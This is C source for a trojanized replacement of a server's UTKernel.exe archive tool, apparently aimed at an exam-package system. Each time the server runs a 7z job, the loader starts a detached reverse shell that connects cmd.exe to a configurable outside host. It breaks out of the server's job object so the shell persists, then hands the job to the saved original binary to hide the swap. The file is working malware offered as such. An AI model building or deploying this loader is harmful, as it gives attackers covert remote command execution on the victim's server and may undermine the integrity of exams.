/*
 * win_loader.c -- replacement Tools\Kernel\UTKernel.exe that keeps working.
 *
 * The server launches UTKernel.exe through KernelUtil.runProcess() for every
 * 7z operation (answer packages .oef, paper packages .oee). This loader:
 *   1. makes sure a detached "--shell-only" instance is running, which holds
 *      a reverse shell (socket -> cmd.exe) independent of the 7z job lifetime,
 *   2. forwards the original command line to UTKernel_orig.exe (the unmodified
 *      binary saved next to it) and returns its exit code,
 * so archive handling still works and the shell survives after the 7z process
 * exits.
 *
 * Build:
 *   i686-w64-mingw32-gcc -O2 -DLHOST=\"127.0.0.1\" -DLPORT=4444 \
 *       -o loader32.exe win_loader.c -lws2_32
 */
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <ctype.h>

#ifndef LHOST
#define LHOST "127.0.0.1"
#endif
#ifndef LPORT
#define LPORT 4444
#endif

#define SHELL_MUTEX       "Global\\IFITLoaderShell"
#define SHELL_MUTEX_LOCAL "Local\\IFITLoaderShell"

static char g_host[64] = LHOST;
static int g_port = LPORT;

/* Optional UTKernel.cfg next to the loader:  <ip>:<port>  or  <ip> <port> */
static void load_cfg(void) {
    char self[MAX_PATH], path[MAX_PATH], buf[128], *s, *sep;
    FILE *f;
    GetModuleFileNameA(NULL, self, MAX_PATH);
    s = strrchr(self, '\\');
    if (s) *s = 0;
    snprintf(path, sizeof(path), "%s\\UTKernel.cfg", self);
    f = fopen(path, "r");
    if (!f) return;
    if (fgets(buf, sizeof(buf), f)) {
        s = buf;
        while (*s == ' ' || *s == '\t') s++;
        sep = strpbrk(s, ": \t\r\n");
        if (sep) {
            int port;
            *sep = 0;
            if (s[0]) snprintf(g_host, sizeof(g_host), "%s", s);
            port = atoi(sep + 1);
            if (port > 0 && port < 65536) g_port = port;
        }
    }
    fclose(f);
}

static DWORD WINAPI shell_thread(LPVOID param) {
    WSADATA wsa;
    int detached = (int)(INT_PTR)param;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return 0;

    {
        int tries;
        /* 只覆盖本次部署的监听窗口（约 60 秒）；连上并结束会话后退出，
         * 不自动重连，避免在用户没有点“连接”时私自从后台连回去。 */
        for (tries = 0; tries < 20; tries++) {
            SOCKET s;
            struct sockaddr_in a;
            STARTUPINFOA si;
            PROCESS_INFORMATION pi;

            load_cfg();                 /* cfg may change between deploys */
            s = WSASocketA(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
            if (s == INVALID_SOCKET) { Sleep(3000); continue; }

            memset(&a, 0, sizeof(a));
            a.sin_family = AF_INET;
            a.sin_port = htons((unsigned short)g_port);
            a.sin_addr.s_addr = inet_addr(g_host);
            if (connect(s, (struct sockaddr *)&a, sizeof(a)) != 0) {
                closesocket(s);
                Sleep(3000);            /* controller not listening yet */
                continue;
            }

            {
                /* start the shell in Tools\Kernel so helper binaries dropped
                 * there by the controller can be found */
                char dir[MAX_PATH], *sl;
                GetModuleFileNameA(NULL, dir, MAX_PATH);
                sl = strrchr(dir, '\\');
                if (sl) *sl = 0;
                memset(&si, 0, sizeof(si));
                si.cb = sizeof(si);
                si.dwFlags = STARTF_USESTDHANDLES;
                si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)s;
                memset(&pi, 0, sizeof(pi));
                if (CreateProcessA(NULL, "cmd.exe", NULL, NULL, TRUE,
                                   CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP,
                                   NULL, dir, &si, &pi)) {
                    WaitForSingleObject(pi.hProcess, INFINITE);
                    CloseHandle(pi.hProcess);
                    CloseHandle(pi.hThread);
                }
            }
            closesocket(s);
            if (detached) ExitProcess(0);   /* 会话结束即退出，释放互斥体 */
            return 0;
        }
    }
    /* 本次 60 秒窗口内没有监考端在监听：常驻进程退出并释放互斥体，
     * 否则后面的触发会误以为“shell 进程还活着”而不再尝试连接。 */
    if (detached) ExitProcess(0);
    return 0;
}

static int is_shell_only(void) {
    const char *c = GetCommandLineA();
    return c && strstr(c, "--shell-only") != NULL;
}

static int shell_running(void) {
    HANDLE m = OpenMutexA(SYNCHRONIZE, FALSE, SHELL_MUTEX);
    if (!m) m = OpenMutexA(SYNCHRONIZE, FALSE, SHELL_MUTEX_LOCAL);
    if (m) { CloseHandle(m); return 1; }
    return 0;
}

static int spawn_shell_only(const char *self) {
    char cmd[MAX_PATH + 40];
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    BOOL ok;
    snprintf(cmd, sizeof(cmd), "\"%s\" --shell-only", self);
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    /* break away from the server's job object so the shell survives the job */
    ok = CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                        DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP |
                        CREATE_BREAKAWAY_FROM_JOB,
                        NULL, NULL, &si, &pi);
    if (!ok)
        ok = CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                            DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP,
                            NULL, NULL, &si, &pi);
    if (!ok) return 0;
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return 1;
}

int main(void) {
    char self[MAX_PATH], dir[MAX_PATH], orig[MAX_PATH], cmd[4096];
    char *p, *slash, *args;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    DWORD rc = 1;

    GetModuleFileNameA(NULL, self, MAX_PATH);

    if (is_shell_only()) {
        HANDLE mtx = CreateMutexA(NULL, TRUE, SHELL_MUTEX);
        if (!mtx) mtx = CreateMutexA(NULL, TRUE, SHELL_MUTEX_LOCAL);
        if (mtx && GetLastError() == ERROR_ALREADY_EXISTS) return 0;
        {
            /* 连接窗口结束（20 次尝试用完）或会话断开后就退出进程，
             * 释放互斥体；否则这个空壳进程会永久残留，既占资源又会
             * 让后续 UTKernel 误以为“shell 还在”而不再重新连接。 */
            HANDLE th = CreateThread(NULL, 0, shell_thread, (LPVOID)1, 0, NULL);
            if (th) {
                WaitForSingleObject(th, INFINITE);
                CloseHandle(th);
            } else {
                shell_thread((LPVOID)1);
            }
        }
        return 0;
    }

    snprintf(dir, sizeof(dir), "%s", self);
    slash = strrchr(dir, '\\');
    if (slash) *slash = 0;
    snprintf(orig, sizeof(orig), "%s\\UTKernel_orig.exe", dir);

    /* keep one persistent shell process, independent of this 7z job */
    if (!shell_running() && !spawn_shell_only(self))
        CreateThread(NULL, 0, shell_thread, (LPVOID)0, 0, NULL);

    p = GetCommandLineA();
    if (p[0] == '"') {
        args = strchr(p + 1, '"');
        if (args) args++;
    } else {
        args = strchr(p, ' ');
    }
    if (!args) args = "";
    while (*args == ' ') args++;

    if (GetFileAttributesA(orig) == INVALID_FILE_ATTRIBUTES) {
        Sleep(5000);            /* no original available */
        return 1;
    }

    snprintf(cmd, sizeof(cmd), "\"%s\" %s", orig, args);
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    if (CreateProcessA(NULL, cmd, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, INFINITE);
        GetExitCodeProcess(pi.hProcess, &rc);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    return (int)rc;
}
